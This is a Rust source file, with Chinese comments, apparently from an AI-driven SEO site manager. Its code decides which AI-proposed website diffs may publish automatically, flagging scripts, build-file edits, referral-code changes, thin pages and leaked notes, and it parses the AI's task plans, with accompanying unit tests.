    // 已有文件里删掉 / 加上的推荐内容（文件，行），最后整份比较
    let (mut money_out, mut money_in): (Vec<(String, String)>, Vec<(String, String)>) = (Vec::new(), Vec::new());
    let files = split_diff(diff);
    let renamed = renamed_source_texts(&files);
    // 生成的清单这次加上 / 删掉的行：清单里点名的字体、图片和清单一起算构建生成的（见 manifest_asset）
    let manifest = |pick: fn(&FileDiff) -> &Vec<String>| files.iter().filter(|f| generated_by_build(&f.file, rules.generated)).flat_map(|f| pick(f).iter().cloned()).collect::<Vec<_>>().join("\n");
    let (m_added, m_removed) = (manifest(|f| &f.added), manifest(|f| &f.removed));
    for f in files.iter().cloned() {
        let file = &f.file;
        // 构建脚本自动重写的数据文件（比如每次构建同步一遍提现手续费）：上线时构建还会再写一遍，不算这次的改动；
        // .pilot/ 是 Pilot 自己的记录（待办、站点说明），不上线
        let doc = content_doc(file);
        if generated_by_build(file, rules.generated) || manifest_asset(file, f.new_file, f.deleted, &m_added, &m_removed) || ((file.starts_with(".pilot/") || file.contains("/.pilot/")) && !doc) {
            continue;
        }
        // scripts/ 里构建和检查都不会跑的辅助脚本（比如放截图用的），只改了数据（说明文字、对照表）：不上线、也改不了及格线，按内容算
        let idle = rules.build_scripts.is_some_and(|b| idle_script(file, b));
        // 截图清单里用 `${B}/support/...` 拼帮助中心网址的行也算数据（只插变量名，见 drop_var_interp）
        // Python 辅助脚本里的元组 `("图名", "说明", "网址", 1)` 是数据，不是调用（见 py_tuples）
        let py = file.ends_with(".py");
        let folded = if py { f.added.clone() } else { fold_template_strings(&f) };
        if idle && !f.deleted && (table_data(file) || folded.iter().chain(&f.removed).all(|l| data_line(l) || data_line(&drop_var_interp(l)) || (py && data_line(&py_tuples(l)))) || literal_data_change(&f, |l| data_line(l) || data_line(&drop_var_interp(l)))) {
            changed += f.added.len().min(f.removed.len()) + f.removed.len();
            new_lines += f.added.len().saturating_sub(f.removed.len());
            continue;
        }
        let data = (data_file(file) || content_json(file)) && (f.added.iter().chain(&f.removed).all(|l| data_line(l)) || literal_data_change(&f, data_line));
        // 翻译文件（Go 站的 internal/i18n/locales/en.toml、locales/zh-CN.json 这类）：只改了「键 = 文字」的行，
        // 就是页面上的标题、描述、正文，按内容算；占位符变了、删了条目、文字里写脚本，照样留给你确认
        let locale = !f.deleted && locale_file(file) && f.added.iter().chain(&f.removed).all(|l| locale_kv(file, l).is_some());
        let data = data || locale;
        // 站点代码：数据文件里混了代码，或模板 / 组件 / 样式 / 前端脚本。
        // 服务端代码（Go 站把页面和标题写在 internal/*.go 里这类）：放进站点清单的照代码设置判断；
        // 「代码改动：全部」时不用放清单，构建、检查、上线后验收兜底（Worker / Functions / API 路由除外）
        // 构建 / 检查 / 部署会跑到的脚本（不管放在哪个目录）：构建时在本机执行，任何等级都不自动改。
        // 构建脚本 import 进来的内容数据模块（dzpto 的文章就写在 src/content/guides.js 里，生成 llms.txt 的脚本要读）
        // 只改了数据行的不算：数据行里没有能执行的东西，按内容算。scripts/ 里的不算数据文件（见 data_file），照样拦
        let in_build_chain = rules.build_scripts.is_some_and(|b| b.iter().any(|s| file.rsplit('/').next() == Some(s.as_str()))) && !data;
        let allowed = hard_forbidden(file) && !never_allow(file) && (listed(file, rules.content_code) || (code == "all" && !edge_runtime(file)));
        let forbidden = (hard_forbidden(file) && !allowed && !data) || in_build_chain;
        let is_code = !data && !forbidden && (allowed || data_file(file) || site_code_file(file) || test_file(file.rsplit('/').next().unwrap_or(file)));
        let article_lines = if is_code && rules.new_content { added_article_lines(&f) } else { 0 };
        if forbidden {
            // 原因写准：构建会跑到的脚本、辅助脚本改了代码、其它一律不改的文件，分开说
            let why = if in_build_chain {
                "构建 / 检查 / 部署会跑到的脚本，构建时在本机执行，不自动改"
            } else if idle {
                "辅助脚本改了代码（只加截图清单这类数据行才放行），不自动上线"
            } else {
                "依赖、构建 / 部署配置、服务端代码不自动改"
            };
            reasons.push(Block { weight: if idle && !in_build_chain { Weight::Note } else { Weight::Ask }, ..block("", format!("{file}：{why}")) });
        } else if redirect_file(file) {
            // 跳转文件：只加站内精确地址的 301 这类按内容算（目标存不存在、盖不盖住已有页面，构建完再对照产物查，见 redirect_problems）
            if let Err(why) = redirect_rules(&f) {
                reasons.push(ask("", format!("{file}：{why}，跳转规则留给你确认")));
            }
        } else if is_code {
            code_files += 1;
            code_lines += f.added.len() + f.removed.len() - article_lines;
            if code == "review" {
                let line = f.added.iter().chain(&f.removed).find(|l| !data_line(l)).map(|l| l.trim().chars().take(60).collect::<String>()).unwrap_or_default();
                reasons.push(ask("", format!("{file}：改了代码（比如「{line}」），这个方案的拦截等级是「稳妥」，代码改动留给你确认")));
            }
        } else if !data && !content_ext.iter().any(|e| file.ends_with(&format!(".{e}"))) {
            reasons.push(block("", format!("{file}：不是页面内容文件")));
        }
        if locale {
            if let Some(why) = locale_problem(file, &f, &renamed, rules.key_uses) {
                reasons.push(block("", format!("{file}：{why}，留给你确认")));
            }
        }
        // 页面文件里内嵌的脚本 / 事件 / iframe；.mdx 的 import / export 行是构建期执行的代码，按代码查。
        // SVG 和 XML（sitemap、RSS / Atom 订阅源）是发布出去的内容，没有东西执行它们，但里面一样能写 <script>
        if is_page_file(file) || file.ends_with(".svg") || file.ends_with(".xml") || locale || doc {
            let mut seen: Vec<&str> = Vec::new();
            for l in net_added(&f) {
                let t = l.trim_start();
                // 翻译文字和 Markdown 一样：里面出现 <script> 就算插脚本
                let markdown = locale || [".md", ".mdx", ".markdown"].iter().any(|e| file.ends_with(e));
                let why = page_risky(l, markdown).filter(|w| !(*w == "内联脚本" && !f.new_file && script_opening_edited(&f, l))).or_else(|| if file.ends_with(".mdx") && (t.starts_with("import ") || t.starts_with("export ")) { risky_code(l) } else { None });
                let Some(why) = why else { continue };
                let kind = risky_kind(why);
                if seen.contains(&why) || rules.lets(kind) {
                    continue;
                }
                seen.push(why);
                reasons.push(block(kind, format!("{file}：页面里{why}（「{}」），留给你确认", l.trim().chars().take(60).collect::<String>())));
            }
            // 改网址、下架：slug / permalink 这些键一变旧网址就 404（没有跳转）；draft / published / noindex 往「不可见」的方向改，页面就消失。
            // 把草稿发布出去（draft: true → false、published: false → true）是正常任务，不拦
            let markdown = [".md", ".mdx", ".markdown"].iter().any(|e| file.ends_with(e));
            if markdown {
                if let Some(key) = url_or_unpublish_change(&f.removed, &f.added) {
                    reasons.push(Block { weight: Weight::Page, ..block("", format!("{file}：改了 {key}（网址或发布状态），旧网址会失效或页面会消失，留给你确认")) });
                }
            }
            if doc {
                if let Some(key) = doc_key_change(&f.removed, &f.added) {
                    reasons.push(ask("", format!("{file}：改了 {key}（网址、语言或发布状态），旧网址会失效或页面会消失，留给你确认")));
                }
            }
        }
        if is_code || template_file(file) {
            // 每种危险写法报一条；方案放行的类型跳过
            let mut seen: Vec<&str> = Vec::new();
            for l in net_added(&f) {
                let Some(why) = risky_code(l) else { continue };
                // import 的是站点本来就装了、或者代码里本来就在用的包（Next 站里 import next/link、布局里已经 import 过的 node:fs）：不是新引入的外部包
                if why == "引入了外部包" && import_package(l).is_some_and(|p| rules.deps.contains(&p)) {
                    continue;
                }
                let kind = risky_kind(why);
                if seen.contains(&why) || rules.lets(kind) {
                    continue;
                }
                // 插的是同一文件里新写的固定 HTML：和直接写进模板一样，按页面内容查（见 static_html_var）
                if why == "直接插入 HTML" && static_html_var(&f.added, l) {
                    continue;
                }
                seen.push(why);
                // 外部脚本由 gate 自己查（见 added_externals）；包没装构建就过不了，改依赖清单另外会拦
                let weight = if matches!(kind, "html" | "package") || why == "引入外部脚本" { Weight::Note } else { Weight::Ask };
                reasons.push(Block { weight, ..block(kind, format!("{file}：新加的代码{why}（「{}」），留给你确认", l.trim().chars().take(60).collect::<String>())) });
            }
        }
        if f.deleted {
            let weight = if is_page_file(file) && !test_source(file) { Weight::Page } else { Weight::Note };
            reasons.push(Block { weight, ..block("", format!("{file}：删除文件不自动执行")) });
            continue;
        }
        if f.new_file {
            new_lines += f.added.len();
            if !rules.new_content {
                reasons.push(ask("", format!("{file}：新内容需要运营人员确认后发布")));
            }
        } else if !is_code {
            // 已有的内容 / 数据文件里多出来的行是新写的内容（比如往文章列表里加一整篇），按新增内容的上限算；被替换的行才算改动
            let replaced = f.added.len().min(f.removed.len());
            // 换掉一行只算一行（差异里它是一删一加）
            changed += f.removed.len();
            new_lines += f.added.len() - replaced;
        } else {
            // 换掉一行只算一行，多出来的代码行照样算
            changed += f.added.len().max(f.removed.len()) - article_lines;
            new_lines += article_lines;
        }
        // 测试代码里的推荐链接是编来验证页面的（cexqa 的 https://mexc.example/r/ref），访客看不到；页面真换了推荐内容，会在页面 / 代码那个文件里查到
        let hidden = test_source(file) && !is_page_file(file);
        if !hidden {
            money_out.extend(f.removed.iter().filter(|r| touches_money(r)).map(|r| (file.clone(), r.clone())));
            // 新文件里的推荐内容也要查（新文章最容易把别人的推荐码带出来）：站点本来就有的链接 / 码（known）不算
            let fresh = |a: &String| touches_money(a) && (!f.new_file || money_atoms(a).iter().any(|at| !rules.known.contains(at)));
            money_in.extend(f.added.iter().filter(|a| fresh(a)).map(|a| (file.clone(), a.clone())));
        }
        // .json 数据文件：不是页面也不算 data 文件，但字符串里的内部用语一样会上线
        let jsonish = file.ends_with(".json") && !data;
        let page = is_page_file(file) || data || jsonish;
        if page {
            // 页面文件看整行；数据文件只看字符串里的文字
            let texts: Vec<String> = f.added.iter().map(|a| if locale { locale_kv(file, a).flatten().map(|kv| kv.1).unwrap_or_default() } else if data || jsonish { split_strings(a).map(|x| x.1).unwrap_or_default() } else { a.clone() }).collect();
            if !rules.lets("leak") {
                for t in &texts {
                    if let Some(m) = leak_marker(t) {
                        reasons.push(block("leak", format!("{file}：{LEAK_NOTE}{m}」），留给你确认")));
                    }
                }
            }
            // 组件、布局是页面的零件（计算器表单、页头），不是读者打开的页面：字数算在用它的页面上，不单独按新页面要求
            if f.new_file && !jsonish && !locale && !component_file(file) && rules.min_page > 0 && !rules.lets("thin") {
                let (mut cjk, mut words) = if data { texts.iter().map(|t| text_parts(&prose_of(&strip_template_tags(t.trim())))).fold((0, 0), |a, b| (a.0 + b.0, a.1 + b.1)) } else { page_own_parts(&texts) };
                // 模板页、壳页面（只放一个组件、正文在数据文件里）：同一次改动里代码 / 数据文件新写的正文一起算
                if template_page_file(file) || (!data && shell_page(file, cjk + words)) {
                    cjk += code_parts.0;
                    words += code_parts.1;
                }
                let n = cjk + words;
                // 词比汉字多：英文等不用汉字的页面，按词数比折算后的下限
                if words > cjk {
                    let floor = word_floor(rules.min_page);
                    if n < floor {
                        reasons.push(block("thin", format!("{file}：新页面正文约 {n} 词，低于这个方案的下限 {floor} 词（{} 字折成英文等按词算的语种），可能讲不完整、容易被当成低质页面，留给你确认（术语解释这类短页可以直接放行）", rules.min_page)));
                    }
                } else if n < rules.min_page {
                    reasons.push(block("thin", format!("{file}：新页面正文约 {n} 字，低于这个方案的下限 {} 字，可能讲不完整、容易被当成低质页面，留给你确认（术语解释这类短页可以直接放行）", rules.min_page)));
                }
            }
        }
    }
    reasons.extend(money_blocks(rules, &money_out, &money_in));
    if code == "small" && (code_lines > SMALL_CODE_LINES || code_files > SMALL_CODE_FILES) {
        reasons.push(ask("", format!("代码改动 {code_lines} 行、{code_files} 个文件，超过「小改动」的上限（{SMALL_CODE_LINES} 行、{SMALL_CODE_FILES} 个文件）")));
    }
    let max = rules.max_changed();
    if changed > max {
        // 你自己填了上限的照着等人；没填用默认值的只记一笔（见 gate）
        let of = if rules.max_lines.is_some() { ask } else { block };
        reasons.push(of("size", format!("改动已有文件 {changed} 行，超过这个方案的单次替换上限（{max} 行，可以在方案的「发布规则」里改）")));
    }
    if new_lines > MAX_NEW_FILE_LINES && !rules.lets("size") {
        reasons.push(block("size", format!("新增文件共 {new_lines} 行，超过自动上线的上限（{MAX_NEW_FILE_LINES} 行）")));
    }
    reasons.sort_by(|a, b| a.text.cmp(&b.text));
    reasons.dedup_by(|a, b| a.text == b.text);
    reasons
}

/// 推荐内容的判定。稳妥：已有文件里删改了带推荐标记的行就拦。标准：改动前后的推荐链接、码、字段不一样才拦（只是挪位置、
/// 改了旁边的说法不算；改动前的站点里本来就有的不算新增，见 `Rules::known`）。放开：只拦删掉或换掉的。点过「这类以后不拦」的都不拦。
/// 每个文件只报一条，列出前几处。
fn money_blocks(rules: &Rules, out: &[(String, String)], ins: &[(String, String)]) -> Vec<Block> {
    if rules.lets("money") || (out.is_empty() && ins.is_empty()) {
        return Vec::new();
    }
    let atoms = |v: &[(String, String)]| v.iter().flat_map(|(f, l)| money_atoms(l).into_iter().map(move |a| (f.clone(), a))).collect::<Vec<_>>();
    let (mut before, mut after) = (atoms(out), atoms(ins));
    if rules.tier != "strict" {
        // 两边都有的抵掉（同一个链接 / 码，挪了位置或换了旁边的说法）
        before.retain(|(_, a)| match after.iter().position(|(_, b)| b == a) {
            Some(i) => {
                after.remove(i);
                false
            }
            None => true,
        });
        // 同一处推荐码写了两遍、删掉其中一遍（比如链接文字里那次）：文件里还留着，不算删掉
        before.retain(|(f, a)| !rules.kept.iter().any(|(g, b)| g == f && b == a));
        after.retain(|(_, a)| !rules.known.contains(a));
        if rules.tier == "open" {
            after.clear();
        }
    }
    let mut files: Vec<&String> = before.iter().chain(&after).map(|(f, _)| f).collect();
    files.sort();
    files.dedup();
    let list = |v: &[(String, String)], f: &str| {
        let xs: Vec<String> = v.iter().filter(|(g, _)| g == f).map(|(_, a)| format!("「{}」", a.chars().take(40).collect::<String>())).collect();
        match xs.len() {
            0 => String::new(),
            n if n > 3 => format!("{} 等 {n} 处", xs[..3].join("")),
            _ => xs.join(""),
        }
    };
    files
        .into_iter()
        .map(|f| {
            let (gone, new) = (list(&before, f), list(&after, f));
            let parts: Vec<String> = [(gone, "删掉或换掉了"), (new, "新增了")].into_iter().filter(|(x, _)| !x.is_empty()).map(|(x, w)| format!("{w}{x}")).collect();
            block("money", format!("{f}：推荐 / 邀请内容有变动，{}", parts.join("，")))
        })
        .collect()
}

/// 计划里的一条任务（模型输出的 JSON）。
#[derive(Clone, Serialize, Deserialize, Debug, Default)]
pub struct PlanTask {
    pub title: String,
    #[serde(default)]
    pub page: String,
    /// meta | content | internal_links | new_content | technical
    #[serde(default)]
    pub change: String,
    #[serde(default)]
    pub why: String,
    #[serde(default, deserialize_with = "lenient_u32")]
    pub priority: u32,
    /// data | gap | topic | positioning | health
    #[serde(default)]
    pub source: String,
    /// 目标查询词
    #[serde(default)]
    pub query: String,
    /// AI 写下的预期效果：上线 4 周后 Pilot 拿它和数据对比。
    #[serde(default)]
    pub expect: Expect,
}

/// 一条任务预期影响什么：哪个指标（ctr / position / impressions / clicks / health）、
/// 哪个查询词（空＝整个页面）、一句话说预期从多少到多少。
#[derive(Clone, Serialize, Deserialize, Debug, Default, PartialEq)]
pub struct Expect {
    #[serde(default)]
    pub metric: String,
    #[serde(default)]
    pub query: String,
    #[serde(default)]
    pub note: String,
}

pub const EXPECT_METRICS: &[&str] = &["ctr", "position", "impressions", "clicks", "health"];

/// 没写预期时按改动类型兜底：改标题描述看点击率，补内容 / 内链看排名，新内容看展现，技术问题看体检。
pub fn default_metric_for(change: &str) -> &'static str {
    match change {
        "meta" | "title" | "meta_description" => "ctr",
        "content" | "internal_links" => "position",
        "new_content" => "impressions",
        "technical" => "health",
        _ => "clicks",
    }
}

/// 从模型回复里取出计划 JSON（```json … ``` 代码块，或回复里第一个 JSON 数组）。
/// 计划回复：`{"positioning": "...", "tasks": [...]}`，也兼容只有任务数组的老格式。
/// 模型把 priority 写成 "1"、1.5、null 都认
fn lenient_u32<'de, D: serde::Deserializer<'de>>(d: D) -> Result<u32, D::Error> {
    let v = serde_json::Value::deserialize(d)?;
    Ok(match v {
        serde_json::Value::Number(n) => n.as_f64().unwrap_or(0.0).max(0.0) as u32,
        serde_json::Value::String(s) => s.trim().parse::<f64>().unwrap_or(0.0).max(0.0) as u32,
        _ => 0,
    })
}

/// 回复里最后一个 ```json 块（模型读站点时可能先展示过别的 JSON）
fn last_json_block(reply: &str) -> Option<String> {
    let i = reply.rfind("```json")?;
    Some(reply[i + 7..].split("```").next().unwrap_or("").to_string())
}

#[cfg(test)]
pub fn parse_plan_full(reply: &str) -> Result<(String, Vec<PlanTask>), String> {
    parse_plan_counted(reply).map(|(p, t, _)| (p, t))
}

/// 同 parse_plan_full，另外返回丢掉了几条（写坏的、没标题的、超过 12 条的），好在作业日志里说一声。
pub fn parse_plan_counted(reply: &str) -> Result<(String, Vec<PlanTask>, usize), String> {
    let body = if let Some(b) = last_json_block(reply) {
        b
    } else {
        let a = reply.find(['{', '[']).ok_or("回复里没有计划（缺少 JSON）")?;
        let b = reply.rfind(['}', ']']).ok_or("回复里没有计划（缺少 JSON）")?;
        reply[a..=b].to_string()
    };
    let v: serde_json::Value = serde_json::from_str(body.trim()).map_err(|e| format!("计划 JSON 无法解析：{e}"))?;
    let positioning = v["positioning"].as_str().unwrap_or_default().to_string();
    let (tasks, dropped) = parse_plan_with_dropped(&format!("```json\n{}\n```", if v.is_array() { v.to_string() } else { v["tasks"].to_string() }))?;
    Ok((positioning, tasks, dropped))
}

/// 计划回复里给运营人员的说明（notes 字段，没有就是空串）。
pub fn parse_plan_notes(reply: &str) -> String {
    let Some(body) = last_json_block(reply) else { return String::new() };
    serde_json::from_str::<serde_json::Value>(body.trim()).ok().and_then(|v| v["notes"].as_str().map(|s| s.trim().chars().take(1000).collect())).unwrap_or_default()
}

#[cfg(test)]
pub fn parse_plan(reply: &str) -> Result<Vec<PlanTask>, String> {
    parse_plan_with_dropped(reply).map(|(t, _)| t)
}

fn parse_plan_with_dropped(reply: &str) -> Result<(Vec<PlanTask>, usize), String> {
    let body = if let Some(b) = last_json_block(reply) {
        b
    } else {
        let a = reply.find('[').ok_or("回复里没有计划（缺少 JSON）")?;
        let b = reply.rfind(']').ok_or("回复里没有计划（缺少 JSON）")?;
        reply[a..=b].to_string()
    };
    let v: serde_json::Value = serde_json::from_str(body.trim()).map_err(|e| format!("计划 JSON 无法解析：{e}"))?;
    let arr = if v.is_array() { v } else { v["tasks"].clone() };
    // 一条写坏了（缺 title、字段类型不对）只丢那一条，不让整份计划作废
    let items = arr.as_array().cloned().ok_or("计划格式不对：tasks 不是数组")?;
    let total = items.len();
    let mut tasks: Vec<PlanTask> = items.into_iter().filter_map(|t| serde_json::from_value(t).ok()).collect();
    tasks.retain(|t| !t.title.trim().is_empty());
    for t in tasks.iter_mut() {
        if !matches!(t.change.as_str(), "meta" | "content" | "internal_links" | "new_content" | "technical") {
            t.change = "content".into();
        }
        t.title = t.title.chars().take(80).collect();
        if !matches!(t.source.as_str(), "data" | "gap" | "topic" | "positioning" | "health") {
            t.source = if t.change == "technical" { "health" } else if t.change == "new_content" { "positioning" } else { "data" }.into();
        }
        t.query = t.query.chars().take(80).collect();
    }
    tasks.truncate(12);
    let dropped = total - tasks.len();
    Ok((tasks, dropped))
}

#[cfg(test)]
mod group_tests {
    use super::*;

    #[test]
    fn orphaned_managed_sites_move_into_a_default_group_with_the_old_rules() {
        let mut c = ManagedConfig { daily_changes: 7, ..Default::default() };
        assert!(adopt_orphans(&mut c, &["a".into(), "b".into()]));
        assert_eq!(c.groups.len(), 1);
        assert_eq!(c.groups[0].sites, vec!["a", "b"]);
        assert_eq!(c.groups[0].daily_changes, 7);
        assert!(!adopt_orphans(&mut c, &["a".into()]), "已在方案里的不再迁移");
        assert_eq!(c.rules_for("a").daily_changes, 7);
    }

    #[test]
    fn plan_brief_carries_goal_actions_topics_and_guidelines() {
        let mut g = ManagedGroup::from_legacy(&ManagedConfig::default(), "x");
        g.goal = "提升中文页的 Google 流量".into();
        g.actions = vec!["meta".into(), "new_content".into()];
        g.topics = "- gate kyc\n\n• gate 手续费\n".into();
        g.guidelines = "用简体中文".into();
        let b = g.brief();
        assert!(b.contains("提升中文页的 Google 流量"));
        assert!(b.contains("改标题和描述、写新页面"));
        assert!(b.contains("不要做：改进已有页面内容"));
        assert!(b.contains("- gate kyc\n- gate 手续费"));
        assert!(b.contains("用简体中文"));
        assert!(g.allows("title") && !g.allows("content"));
        assert!(validate_group(&ManagedGroup { actions: vec![], ..g.clone() }).is_err());
        assert!(validate_group(&ManagedGroup { actions: vec!["deploy".into()], ..g }).is_err());
    }

    #[test]
    fn notes_in_the_docs_folder_are_not_pages() {
        let note = "diff --git a/docs/evidence/guide.md b/docs/evidence/guide.md\nnew file mode 100644\n--- /dev/null\n+++ b/docs/evidence/guide.md\n@@ -0,0 +1 @@\n+# US stock perpetuals comparison guide\n";
        let page = "diff --git a/internal/web/learn/a.html b/internal/web/learn/a.html\n--- a/internal/web/learn/a.html\n+++ b/internal/web/learn/a.html\n@@ -1 +1 @@\n-旧\n+新\n";
        let both = format!("{note}{page}");
        assert!(managed_verdict(note, true, 1500, "all", &[]).iter().any(|r| r.contains("低于这个方案的下限")));
        let kept = without_internal_docs(&both);
        assert_eq!(kept, page);
        assert!(managed_verdict(&kept, true, 1500, "all", &[]).is_empty());
        assert!(new_page_files(&kept).is_empty());
        // docs 下不是 Markdown 的、别的目录里的 docs、从外面挪进 docs 的都照常判断
        for keep in ["diff --git a/docs/a.html b/docs/a.html\n+x\n", "diff --git a/site/docs/a.md b/site/docs/a.md\n+x\n", "diff --git a/src/content/a.md b/docs/a.md\n-x\n"] {
            assert_eq!(without_internal_docs(keep), keep);
        }
    }

    #[test]
    fn a_docs_site_publishes_its_docs_folder() {
        let dir = std::env::temp_dir().join(format!("pilot-docs-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&dir).unwrap();
        assert!(!docs_are_published(&dir, "dist"));
        assert!(docs_are_published(&dir, "docs"));
        assert!(docs_are_published(&dir, "./docs/.vitepress/dist"));
        std::fs::write(dir.join("package.json"), r#"{"devDependencies":{"astro":"5"}}"#).unwrap();
        assert!(!docs_are_published(&dir, "dist"));
        std::fs::write(dir.join("package.json"), r#"{"devDependencies":{"vitepress":"1"}}"#).unwrap();
        assert!(docs_are_published(&dir, "dist"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn thin_new_pages_and_leaked_internal_notes_are_not_auto_shipped() {
        let thin = "diff --git a/src/content/a.md b/src/content/a.md\nnew file mode 100644\n--- /dev/null\n+++ b/src/content/a.md\n@@ -0,0 +1,4 @@\n+---\n+title: 很短的页面\n+---\n+只有一句话。\n";
        let r = managed_verdict(thin, true, 1500, "review", &[]);
        assert!(r.iter().any(|x| x.contains("低于这个方案的下限")), "{r:?}");
        assert!(managed_verdict(thin, true, 0, "review", &[]).is_empty(), "下限 0＝不检查");
        let body: String = "这是一段足够长的正文，讲清楚了具体步骤、注意事项和常见错误。".repeat(60);
        let full = format!("diff --git a/src/content/b.md b/src/content/b.md\nnew file mode 100644\n--- /dev/null\n+++ b/src/content/b.md\n@@ -0,0 +1,4 @@\n+---\n+title: 完整的页面\n+---\n+{body}\n");
        assert!(managed_verdict(&full, true, 1500, "review", &[]).is_empty(), "{:?}", managed_verdict(&full, true, 1500, "review", &[]));
        let leak = "diff --git a/src/content/c.md b/src/content/c.md\n--- a/src/content/c.md\n+++ b/src/content/c.md\n@@ -1 +1 @@\n-旧\n+步骤三（待补图）点击确认\n";
        assert!(managed_verdict(leak, true, 1500, "review", &[]).iter().any(|x| x.contains("待补图")));
        assert_eq!(text_units("Gate KYC 认证"), 4);
        // 英文页按词比折算后的下限（1500 字 → 900 词）：stocknas 英文版 1483 词不算薄，600 词还算
        let en = |n: usize| format!("diff --git a/web/guides/x.en.html b/web/guides/x.en.html\nnew file mode 100644\n--- /dev/null\n+++ b/web/guides/x.en.html\n@@ -0,0 +1 @@\n+<p>{}</p>\n", "word ".repeat(n));
        assert!(managed_verdict(&en(1483), true, 1500, "review", &[]).is_empty());
        let r = managed_verdict(&en(600), true, 1500, "review", &[]);
        assert!(r.iter().any(|x| x.contains("约 600 词，低于这个方案的下限 900 词")), "{r:?}");
        // 模板站（vibcg AUSTRAC 英文页）：模板里的正文 + 同一次新加的 Go 文件里的正文一起算；模板指令不算
        let para = |i: usize| format!("Registered exchanges in Australia must enrol with AUSTRAC and keep records number {i} for seven years.");
        let tpl: String = (0..14).map(|i| format!("+<p>{}</p>\n+<p>{{{{ .Updated }}}}</p>\n", para(i))).collect();
        let go: String = (0..12).map(|i| format!("+\t\tBody: \"{}\",\n", para(i))).collect();
        let page = format!("diff --git a/internal/webapp/templates/austrac-en.gohtml b/internal/webapp/templates/austrac-en.gohtml\nnew file mode 100644\n--- /dev/null\n+++ b/internal/webapp/templates/austrac-en.gohtml\n@@ -0,0 +1,28 @@\n{tpl}");
        let gof = format!("diff --git a/internal/webapp/austrac_en.go b/internal/webapp/austrac_en.go\nnew file mode 100644\n--- /dev/null\n+++ b/internal/webapp/austrac_en.go\n@@ -0,0 +1,12 @@\n{go}");
        let thin_of = |d: &str| managed_verdict(d, true, 450, "all", &[]).into_iter().filter(|x| x.contains("低于这个方案的下限")).collect::<Vec<_>>();
        assert!(!thin_of(&page).is_empty(), "只有模板：偏短");
        assert!(thin_of(&(page.clone() + &gof)).is_empty(), "{:?}", thin_of(&(page.clone() + &gof)));
        // Markdown 页面不加代码文件的字数
        let md = "diff --git a/src/content/a.md b/src/content/a.md\nnew file mode 100644\n--- /dev/null\n+++ b/src/content/a.md\n@@ -0,0 +1 @@\n+只有一句话。\n";
        assert!(!thin_of(&(md.to_string() + &gof)).is_empty());
        // 壳页面（tailcan 热量总表）：页面只放一个组件，正文在同一次改动的数据文件里
        let shell = "diff --git a/src/pages/cat-food/calories.astro b/src/pages/cat-food/calories.astro\nnew file mode 100644\n--- /dev/null\n+++ b/src/pages/cat-food/calories.astro\n@@ -0,0 +1,4 @@\n+---\n+import FilterPage from '../../components/FilterPage.astro';\n+---\n+<FilterPage slug=\"calories\" />\n";
        let data: String = (0..24).map(|i| format!("+      `{}`,\n", para(i))).collect();
        let dataf = format!("diff --git a/src/data/filters.ts b/src/data/filters.ts\n--- a/src/data/filters.ts\n+++ b/src/data/filters.ts\n@@ -1,1 +1,25 @@\n{data}");
        assert!(!thin_of(shell).is_empty());
        assert!(thin_of(&(shell.to_string() + &dataf)).is_empty(), "{:?}", thin_of(&(shell.to_string() + &dataf)));
        assert_eq!(shell_pages(shell), vec!["src/pages/cat-food/calories.astro".to_string()]);
        // 组件不按新页面数字数（oknax 强平计算器表单）
        let comp = "diff --git a/src/components/zh/LiquidationCalculator.astro b/src/components/zh/LiquidationCalculator.astro\nnew file mode 100644\n--- /dev/null\n+++ b/src/components/zh/LiquidationCalculator.astro\n@@ -0,0 +1 @@\n+<div class=\"calc grid gap-5\"><legend>方向</legend></div>\n";
        assert!(thin_of(comp).is_empty());
        assert!(component_file("src/components/zh/A.astro") && component_file("src/layouts/Base.astro") && !component_file("src/pages/components.astro") && !component_file("src/views/zh/tools/A.astro"));
    }

    #[test]
    fn plan_replies_carry_positioning_and_tasks() {
        let r = "好的\n```json\n{\"positioning\":\"面向中文用户的交易所教程站\",\"tasks\":[{\"title\":\"写 KYC 教程\",\"change\":\"new_content\"}]}\n```";
        let (p, t) = parse_plan_full(r).unwrap();
        assert_eq!(p, "面向中文用户的交易所教程站");
        assert_eq!(t[0].change, "new_content");
        assert!(parse_plan_notes(r).is_empty());
        let withn = "```json\n{\"notes\":\"目标写了不写新页面，本周按目标来\",\"tasks\":[]}\n```";
        assert_eq!(parse_plan_notes(withn), "目标写了不写新页面，本周按目标来");
        let (p, t) = parse_plan_full("[{\"title\":\"x\",\"change\":\"meta\"}]").unwrap();
        assert!(p.is_empty() && t.len() == 1);
    }

    #[test]
    fn old_levels_move_into_plans_once() {
        let mk = |id: &str, level: u8| {
            let mut s: crate::sites::Site = serde_json::from_value(serde_json::json!({ "id": id, "name": id, "domain": "", "source": "local", "local_dir": "/tmp", "created_at": 0, "updated_at": 0 })).unwrap();
            s.ops.level = level;
            s
        };
        let mut four = mk("d", 4);
        four.ops.whitelist = vec!["title".into(), "internal_links".into()];
        let sites = vec![mk("a", 1), mk("b", 2), mk("c", 3), four, mk("e", 5)];
        let mut c = ManagedConfig::default();
        let moved = migrate_levels(&mut c, &sites);
        assert_eq!(moved.len(), 4, "第 5 档不在这里迁移");
        let g_of = |id: &str| c.group_of(id).unwrap().clone();
        assert_eq!(g_of("a").id, g_of("b").id);
        assert_eq!(g_of("a").autonomy, "suggest");
        assert_eq!(g_of("c").autonomy, "review");
        assert_eq!(g_of("d").autonomy, "auto");
        assert_eq!(g_of("d").actions, vec!["internal_links", "meta"]);
        assert_eq!(g_of("d").new_content, "review");
        assert!(migrate_levels(&mut c, &sites).is_empty(), "只迁移一次");
        assert_eq!(level_of("review"), 3);
    }

    #[test]
    fn a_stopped_site_or_paused_group_does_not_run() {
        let mut g = ManagedGroup::from_legacy(&ManagedConfig::default(), "x");
        g.sites = vec!["a".into(), "b".into()];
        g.stopped = vec!["b".into()];
        assert!(g.active_for("a"));
        assert!(!g.active_for("b"));
        g.paused = true;
        assert!(!g.active_for("a"));
        assert!(validate_group(&ManagedGroup { name: " ".into(), ..g.clone() }).is_err());
        assert!(validate_group(&ManagedGroup { brain: "codex".into(), model: "gpt-6-sol".into(), ..g }).is_ok(), "Codex 可以用（托管时断网运行）");
    }
}

#[cfg(test)]
mod sitemap_tests {
    use super::*;
    #[test]
    fn lines_git_shows_as_removed_and_added_are_not_new_scripts() {
        let script = "<script async src=\"https://www.googletagmanager.com/gtag/js?id=G-1\"></script>";
        let diff = |added: &[&str], removed: &[&str]| {
            let mut d = String::from("diff --git a/site/a/index.html b/site/a/index.html\n--- a/site/a/index.html\n+++ b/site/a/index.html\n@@ -1 +1 @@\n");
